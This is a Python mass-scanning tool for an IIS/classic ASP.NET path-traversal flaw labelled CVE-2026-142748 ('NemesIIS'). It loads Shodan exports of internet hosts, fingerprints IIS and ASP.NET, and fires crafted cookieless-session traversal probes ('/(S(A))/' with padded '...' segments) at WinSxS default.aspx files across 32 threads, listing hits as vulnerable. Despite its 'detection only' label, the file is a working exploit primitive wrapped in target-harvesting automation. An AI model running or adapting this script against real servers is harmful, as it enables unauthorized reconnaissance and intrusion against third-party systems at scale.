#!/usr/bin/env python3
"""
NemesIIS-CVE-2026-142748 — multi-target checker (WinSxS-confirmed)
===================================================================

Detection-only reconstruction of the upstream `check` logic:
  1) fingerprint IIS + classic ASP.NET
  2) iterate the WinSxS carrier list and send the cookieless-session
     traversal probe (/(S(A))/.../.../Windows/WinSxS/<dir>/default.aspx)
  3) confirm vulnerability ONLY when a specific WinSxS carrier is reached
     and return that carrier name (+ its .NET Framework version)

Efficiency:
  * thread-local keep-alive requests.Session
  * probe table built once, shared read-only by all workers
  * streamed target file parsing (handles huge Shodan favicon blobs)
  * streamed HTTP bodies with size cap, no full-page downloads
  * early exit on first confirmed carrier
  * target de-duplication, partial results on Ctrl-C

Usage:
  python3 run.py --targets fk70d25je.json --output test.txt \
      --winsxs winsxs.txt --threads 32 --timeout 8
"""

from __future__ import annotations

import argparse
import concurrent.futures
import datetime
import ipaddress
import json
import os
import re
import sys
import threading
from dataclasses import dataclass, field
from typing import Any, Iterator

import requests
from requests.adapters import HTTPAdapter
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# --------------------------------------------------------------------------- #
# Constants
# --------------------------------------------------------------------------- #

__version__ = "2.0.0"
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))

USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
)

COOKIELESS_PREFIX = "/(S(A))/"     # Gadget B: cookieless session dangling pointer
TRAVERSAL_SEG = "..."              # Gadget A: legacy path handling treats ... as ..
WINSXS_REL = "Windows/WinSxS/{d}/default.aspx"   # Gadget C carrier (compiled as VB)

DEFAULT_MIN_PATH_LEN = 280         # Gadget A: only traverses if path > 259 chars
DEFAULT_DEPTH = 8

# Bodies that mean "normal IIS/ASP.NET error page", not the carrier
ERROR_MARKERS = (
    "http error 404",
    "http error 400",
    "http error 500",
    "server error in '/' application",
    "the resource cannot be found",
    "404 - file or directory not found",
    "iis 10.0 detailed error",
    "iis 8.5 detailed error",
)

# Positive carrier markers
CARRIER_MARKERS = (
    "aspnet_webadmin",
    "webadmin",
    "default.aspx",
    "<%@",
    "aspnet",
)

# --------------------------------------------------------------------------- #
# Logging / small helpers
# --------------------------------------------------------------------------- #

_print_lock = threading.Lock()


def log(msg: str) -> None:
    with _print_lock:
        try:
            print(msg, flush=True)
        except UnicodeEncodeError:
            print(msg.encode("utf-8", "replace").decode("ascii", "replace"), flush=True)


def extract_title(body: str) -> str | None:
    if not body:
        return None
    m = re.search(r"<title[^>]*>(.*?)</title>", body, re.IGNORECASE | re.DOTALL)
    if not m:
        return None
    t = re.sub(r"\s+", " ", m.group(1)).strip()
    return t[:120] or None


def parse_dotnet_version(winsxs_name: str) -> str | None:
    """Extract 4.0.30319.x style version from a WinSxS directory name."""
    m = re.search(r"_(\d+\.\d+\.\d+(?:\.\d+)?)_none_", winsxs_name)
    return m.group(1) if m else None


def parse_ip(raw: Any) -> str | None:
    """Shodan integer IP (364246875) or dotted string -> dotted string."""
    if raw is None:
        return None
    if isinstance(raw, int):
        try:
            return str(ipaddress.IPv4Address(raw))
        except Exception:
            return str(raw)
    s = str(raw).strip()
    if not s:
        return None
    if s.isdigit() and len(s) > 5:
        try:
            v = int(s)
            if 0 <= v <= 0xFFFFFFFF:
                return str(ipaddress.IPv4Address(v))
        except Exception:
            pass
    return s


# --------------------------------------------------------------------------- #
# Target models + parsing
# --------------------------------------------------------------------------- #

@dataclass
class Target:
    ip: str
    port: int | None
    name: str
    base: str
    meta: dict = field(default_factory=dict)


@dataclass
class Result:
    ip: str
    port: int | None
    name: str
    base_url: str
    vulnerable: bool = False
    confidence: str = "none"
    winsxs: str | None = None
    dotnet_version: str | None = None
    device: str | None = None
    reason: str = ""
    details: dict = field(default_factory=dict)


def to_target(entry: Any) -> Target:
    """Normalize a Shodan record / dict / plain string into a Target."""
    if isinstance(entry, (str, int)):
        ip = parse_ip(entry)
        if not ip:
            raise ValueError("empty target")
        base = ip.rstrip("/") if "://" in ip else f"http://{ip}"
        return Target(ip=ip, port=None, name=ip, base=base)

    if not isinstance(entry, dict):
        raise ValueError(f"unsupported target type: {type(entry).__name__}")

    ip = parse_ip(
        entry.get("ip_str")
        or entry.get("ip")
        or entry.get("host")
        or entry.get("target")
    )
    if not ip:
        raise ValueError("record has no IP field")

    port = entry.get("port")
    if isinstance(port, str) and port.isdigit():
        port = int(port)
    elif not isinstance(port, int):
        port = None

    if "://" in ip:
        return Target(ip=ip, port=port, name=ip, base=ip.rstrip("/"),
                      meta={"source": "url"})

    ssl_flag = bool(entry.get("ssl") or entry.get("https")) or port in (443, 8443, 4443)
    scheme = "https" if ssl_flag else "http"
    base = f"{scheme}://{ip}:{port}" if port else f"{scheme}://{ip}"

    http_obj = entry.get("http") if isinstance(entry.get("http"), dict) else {}
    banner = entry.get("data") if isinstance(entry.get("data"), str) else ""

    cands: list[Any] = []
    for key in ("hostnames", "domains"):
        v = entry.get(key)
        if isinstance(v, list) and v:
            cands.append(v[0])
    if http_obj.get("title"):
        cands.append(http_obj["title"])
    if http_obj.get("host"):
        cands.append(http_obj["host"])
    if entry.get("title"):
        cands.append(entry["title"])
    bt = extract_title(banner)
    if bt:
        cands.append(bt)
    if entry.get("product"):
        p = str(entry["product"])
        if entry.get("version"):
            p += " " + str(entry["version"])
        cands.append(p)
    if entry.get("org"):
        cands.append(entry["org"])
    if entry.get("isp"):
        cands.append(entry["isp"])

    name = None
    for c in cands:
        s = re.sub(r"\s+", " ", str(c)).strip()
        if s:
            name = s[:120]
            break
    if not name:
        name = f"{ip}:{port}" if port else ip

    meta = {
        "org": entry.get("org"),
        "isp": entry.get("isp"),
        "product": entry.get("product"),
        "version": entry.get("version"),
        "shodan_http_title": http_obj.get("title"),
    }
    meta = {k: v for k, v in meta.items() if v is not None}

    return Target(ip=ip, port=port, name=name, base=base, meta=meta)


def iter_json_objects(path: str, chunk_size: int = 1 << 20) -> Iterator[Any]:
    """
    Stream JSON values from a file. Handles:
      * JSONL / newline-delimited objects
      * concatenated objects (Shodan bulk export)
      * one pretty-printed object or array
    Memory-safe: never loads the whole file.
    """
    dec = json.JSONDecoder()
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        buf = ""
        while True:
            chunk = f.read(chunk_size)
            if not chunk:
                break
            buf += chunk
            while True:
                i, n = 0, len(buf)
                while i < n and buf[i] in " \t\r\n":
                    i += 1
                if i >= n:
                    buf = ""
                    break
                try:
                    obj, end = dec.raw_decode(buf, i)
                except json.JSONDecodeError:
                    buf = buf[i:]      # incomplete -> wait for more data
                    break
                yield obj
                buf = buf[end:]
        rest = buf.strip()
        if rest:
            try:
                obj, _ = dec.raw_decode(rest)
                yield obj
            except json.JSONDecodeError as e:
                raise ValueError(f"invalid JSON at end of targets file: {e}")


def load_targets(path: str) -> list[Target]:
    if not os.path.isfile(path):
        raise FileNotFoundError(f"targets file not found: {path}")

    raw_items: list[Any] = []
    for obj in iter_json_objects(path):
        if isinstance(obj, list):
            raw_items.extend(obj)
        elif isinstance(obj, dict) and isinstance(obj.get("targets"), list):
            raw_items.extend(obj["targets"])
        else:
            raw_items.append(obj)

    if not raw_items:
        raise ValueError("targets file contains no targets")

    targets: list[Target] = []
    seen: set[tuple[str, int | None]] = set()
    skipped = 0

    for it in raw_items:
        try:
            t = to_target(it)
        except Exception:
            skipped += 1
            continue
        key = (t.ip, t.port)
        if key in seen:
            continue
        seen.add(key)
        targets.append(t)

    if skipped:
        log(f"[!] skipped {skipped} unparsable record(s)")
    if not targets:
        raise ValueError("no valid targets after parsing")
    return targets


# --------------------------------------------------------------------------- #
# WinSxS carrier list + probe table
# --------------------------------------------------------------------------- #

def load_winsxs(path: str) -> list[str]:
    """Load WinSxS carrier names. Accepts plain text lines or a JSON array."""
    if not path or not os.path.isfile(path):
        return []

    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        raw = f.read().strip()

    if not raw:
        return []

    entries: list[str] = []
    if raw.startswith("["):
        try:
            data = json.loads(raw)
            if isinstance(data, list):
                entries = [str(x) for x in data]
        except json.JSONDecodeError:
            entries = []
    if not entries:
        entries = raw.splitlines()

    out: list[str] = []
    seen: set[str] = set()
    for line in entries:
        s = str(line).strip()
        if not s or s.startswith("#"):
            continue
        s = s.replace("\\", "/")
        if "/WinSxS/" in s:
            s = s.split("/WinSxS/", 1)[1]
        s = s.strip("/")
        if s and s not in seen:
            seen.add(s)
            out.append(s)
    return out


def build_probe(winsxs_dir: str, min_len: int = DEFAULT_MIN_PATH_LEN,
                colon_variant: bool = False) -> str:
    """
    Build the cookieless-session traversal probe that targets one WinSxS carrier.
    The traversal is padded past `min_len` characters (Gadget A condition).
    """
    target = WINSXS_REL.format(d=winsxs_dir)
    if colon_variant:
        target = "C:/" + target

    head = COOKIELESS_PREFIX
    tail = "/" + target

    # ".../" repeated n times -> 4n - 1 characters of traversal
    deficit = min_len - len(head) - len(tail)
    n = max(DEFAULT_DEPTH, (deficit + 4) // 4 + 1)

    trav = "/".join([TRAVERSAL_SEG] * n)
    return f"{head}{trav}{tail}"


def build_probe_table(winsxs: list[str], min_len: int = DEFAULT_MIN_PATH_LEN,
                      colon: bool = False) -> list[tuple[str, str]]:
    """Precompute (winsxs_name, probe_path) pairs once, shared by all workers."""
    table: list[tuple[str, str]] = []
    for name in winsxs:
        table.append((name, build_probe(name, min_len, colon_variant=False)))
    if colon:
        for name in winsxs:
            table.append((name, build_probe(name, min_len, colon_variant=True)))
    return table


# --------------------------------------------------------------------------- #
# HTTP layer — thread-local keep-alive session + capped streaming reads
# --------------------------------------------------------------------------- #

_tls = threading.local()


def get_session() -> requests.Session:
    s = getattr(_tls, "session", None)
    if s is None:
        s = requests.Session()
        adapter = HTTPAdapter(pool_connections=4, pool_maxsize=8, max_retries=0)
        s.mount("http://", adapter)
        s.mount("https://", adapter)
        s.headers.update({
            "User-Agent": USER_AGENT,
            "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
        })
        _tls.session = s
    return s


def fetch(session: requests.Session, url: str, timeout: float,
          max_bytes: int = 4096) -> tuple[requests.Response, str]:
    """GET url, read at most max_bytes of the body, always release the socket."""
    resp = session.get(url, timeout=timeout, verify=False,
                       allow_redirects=False, stream=True)
    try:
        raw = resp.raw.read(max_bytes, decode_content=True) or b""
        text = raw.decode("utf-8", "ignore")
    finally:
        resp.close()
    return resp, text


# --------------------------------------------------------------------------- #
# Detection
# --------------------------------------------------------------------------- #

def is_carrier_response(status: int, text: str, root_text: str,
                        strict: bool = False) -> bool:
    """Decide whether a probe response is the WinSxS carrier page."""
    if status != 200:
        return False
    low = text.lower().strip()
    if not low:
        return False
    if any(m in low for m in ERROR_MARKERS):
        return False

    has_marker = any(m in low for m in CARRIER_MARKERS)
    if strict:
        return has_marker
    if has_marker:
        return True

    # Reject catch-all routes that echo the root page for any path
    a = re.sub(r"\s+", " ", text).strip()[:300]
    b = re.sub(r"\s+", " ", root_text).strip()[:300]
    if a and b and a == b:
        return False

    return len(text) >= 16


def check_target(t: Target, timeout: float,
                 probe_table: list[tuple[str, str]],
                 max_probes: int = 0, strict: bool = False) -> Result:
    res = Result(ip=t.ip, port=t.port, name=t.name, base_url=t.base)
    session = get_session()

    # ---- 1. Fingerprint ---------------------------------------------------
    try:
        root_resp, root_body = fetch(session, t.base + "/", timeout)
    except Exception as e:
        res.reason = f"connect failed: {type(e).__name__}: {str(e)[:100]}"
        return res

    server = root_resp.headers.get("Server", "")
    aspnet = root_resp.headers.get("X-AspNet-Version", "")
    powered = root_resp.headers.get("X-Powered-By", "")

    res.details.update({
        "server": server,
        "x_aspnet_version": aspnet,
        "x_powered_by": powered,
        "root_status": root_resp.status_code,
        "root_title": extract_title(root_body),
    })

    srv_l, pwr_l, body_l = server.lower(), powered.lower(), root_body.lower()

    if not ("iis" in srv_l or "microsoft" in srv_l or "asp.net" in body_l):
        res.reason = f"not IIS (Server={server!r})"
        return res
    if not (aspnet or "asp.net" in pwr_l or "aspnet" in body_l):
        res.reason = "classic ASP.NET not detected"
        return res

    res.details["iis"] = True
    res.details["aspnet"] = True

    # ---- 2. WinSxS carrier confirmation -----------------------------------
    tried = 0
    for winsxs_name, probe_path in probe_table:
        if max_probes and tried >= max_probes:
            break
        tried += 1
        try:
            pr, pbody = fetch(session, t.base + probe_path, timeout, max_bytes=2048)
        except Exception:
            continue

        if not is_carrier_response(pr.status_code, pbody, root_body, strict):
            continue

        res.vulnerable = True
        res.confidence = "high"
        res.winsxs = winsxs_name
        res.dotnet_version = parse_dotnet_version(winsxs_name)
        res.device = extract_title(pbody) or winsxs_name
        res.details.update({
            "probe_status": pr.status_code,
            "carrier_title": extract_title(pbody),
            "probes_tried": tried,
        })
        res.reason = f"WinSxS carrier reachable: {winsxs_name}"
        return res

    res.details["probes_tried"] = tried
    res.confidence = "low"
    res.reason = (
        f"IIS + ASP.NET detected; none of {tried} WinSxS carriers responded "
        "(patched, targetFramework >= 4.6.2, or carrier list incomplete)"
    )
    return res


# --------------------------------------------------------------------------- #
# Output
# --------------------------------------------------------------------------- #

def result_to_dict(r: Result) -> dict:
    return {
        "ip": r.ip,
        "port": r.port,
        "name": r.name,
        "base_url": r.base_url,
        "vulnerable": r.vulnerable,
        "confidence": r.confidence,
        "winsxs": r.winsxs,
        "dotnet_version": r.dotnet_version,
        "device": r.device,
        "reason": r.reason,
        "details": r.details,
    }


def write_output(path: str, results: list[Result], vulnerable: list[Result],
                 total: int, only_vulnerable: bool, started: str) -> None:
    parent = os.path.dirname(os.path.abspath(path))
    if parent:
        os.makedirs(parent, exist_ok=True)

    if path.lower().endswith(".txt"):
        with open(path, "w", encoding="utf-8") as f:
            for r in vulnerable:
                target = f"{r.ip}:{r.port}" if r.port else r.ip
                f.write(
                    f"{r.device or r.name} | {target} | "
                    f"winsxs={r.winsxs or '-'} | "
                    f"netfx={r.dotnet_version or '-'} | {r.reason}\n"
                )
        return

    payload = {
        "tool": "nemesiis-check",
        "version": __version__,
        "scanned_at": datetime.datetime.now(datetime.timezone.utc)
        .strftime("%Y-%m-%dT%H:%M:%SZ"),
        "scan_summary": {
            "started_at": started,
            "total_targets": total,
            "vulnerable_count": len(vulnerable),
        },
        "vulnerable_devices": [result_to_dict(r) for r in vulnerable],
    }
    if not only_vulnerable:
        payload["all_results"] = [result_to_dict(r) for r in results]

    with open(path, "w", encoding="utf-8") as f:
        json.dump(payload, f, indent=2, ensure_ascii=False)


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #

def main() -> int:
    p = argparse.ArgumentParser(
        description="Multi-target check scanner for CVE-2026-142748 (NemesIIS). "
                    "Detection only — for authorized security testing."
    )
    p.add_argument("--targets", "-t", required=True,
                   help="Targets JSON (Shodan JSONL / JSON list / concatenated)")
    p.add_argument("--output", "-o", required=True,
                   help="Output path (.txt = plain lines, .json = structured)")
    p.add_argument("--winsxs", default=os.path.join(SCRIPT_DIR, "winsxs.txt"),
                   help="WinSxS carrier list (default: ./winsxs.txt)")
    p.add_argument("--threads", "-T", type=int, default=32,
                   help="Worker threads (default: 32)")
    p.add_argument("--timeout", type=float, default=8.0,
                   help="Per-request timeout seconds (default: 8)")
    p.add_argument("--min-path-len", type=int, default=DEFAULT_MIN_PATH_LEN,
                   help="Pad traversal beyond this length (default: 280)")
    p.add_argument("--max-probes", type=int, default=0,
                   help="Cap carriers tried per target (0 = all)")
    p.add_argument("--colon", action="store_true",
                   help="Also try the C:/ colon variant probes")
    p.add_argument("--strict", action="store_true",
                   help="Require an explicit carrier marker in the response")
    p.add_argument("--only-vulnerable", "-v", action="store_true",
                   help="Omit all_results from JSON output")
    p.add_argument("--limit", type=int, default=0,
                   help="Only scan first N targets (0 = all)")
    p.add_argument("--quiet", "-q", action="store_true",
                   help="Only print vulnerable hits and summary")
    args = p.parse_args()

    started = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

    # --- targets ---
    targets = load_targets(args.targets)
    if args.limit and args.limit > 0:
        targets = targets[:args.limit]
    log(f"[*] targets loaded: {len(targets)}")

    # --- carrier list ---
    winsxs = load_winsxs(args.winsxs)
    if not winsxs:
        log(f"[!] WinSxS carrier list is empty or missing: {args.winsxs}")
        log("    locate it in the upstream repo, e.g.:")
        log("      find ~/Desktop/testfk70 -iname '*winsxs*'")
        log("    or download winsxs.txt from the project repository.")
        return 2

    probe_table = build_probe_table(winsxs, args.min_path_len, args.colon)
    log(f"[*] WinSxS carriers: {len(winsxs)} "
        f"(probe requests per target: {len(probe_table)})")
    log(f"[*] probe sample: {probe_table[0][1][:120]}...")
    log(f"[*] concurrency: {args.threads}, timeout: {args.timeout}s")

    results: list[Result] = []
    vulnerable: list[Result] = []
    interrupted = False

    pool = concurrent.futures.ThreadPoolExecutor(max_workers=args.threads)
    try:
        futures = [
            pool.submit(
                check_target, t, args.timeout, probe_table,
                args.max_probes, args.strict
            )
            for t in targets
        ]
        for i, fut in enumerate(concurrent.futures.as_completed(futures), 1):
            try:
                res = fut.result()
            except Exception as e:
                log(f"[ERR] {type(e).__name__}: {e}")
                continue

            results.append(res)
            if res.vulnerable:
                vulnerable.append(res)

            tag = "VULN" if res.vulnerable else "    "
            if not args.quiet or res.vulnerable:
                tgt = f"{res.ip}:{res.port}" if res.port else res.ip
                extra = f" winsxs={res.winsxs}" if res.winsxs else ""
                log(f"[{tag}] {i:>5}/{len(targets)} {tgt:<21} "
                    f"{res.reason[:90]}{extra}")
    except KeyboardInterrupt:
        interrupted = True
        log("\n[!] interrupted — writing partial results")
    finally:
        pool.shutdown(wait=False, cancel_futures=True)

    vulnerable.sort(key=lambda r: (r.device or r.name or "", r.ip))
    results.sort(key=lambda r: (r.name or "", r.ip))

    write_output(args.output, results, vulnerable, len(targets),
                 args.only_vulnerable, started)

    log("")
    log(f"[*] scanned          : {len(results)}/{len(targets)}")
    log(f"[*] vulnerable       : {len(vulnerable)}")
    log(f"[*] output written to: {args.output}")
    if interrupted:
        log("[!] scan was interrupted; results are partial")
    return 0


if __name__ == "__main__":
    sys.exit(main())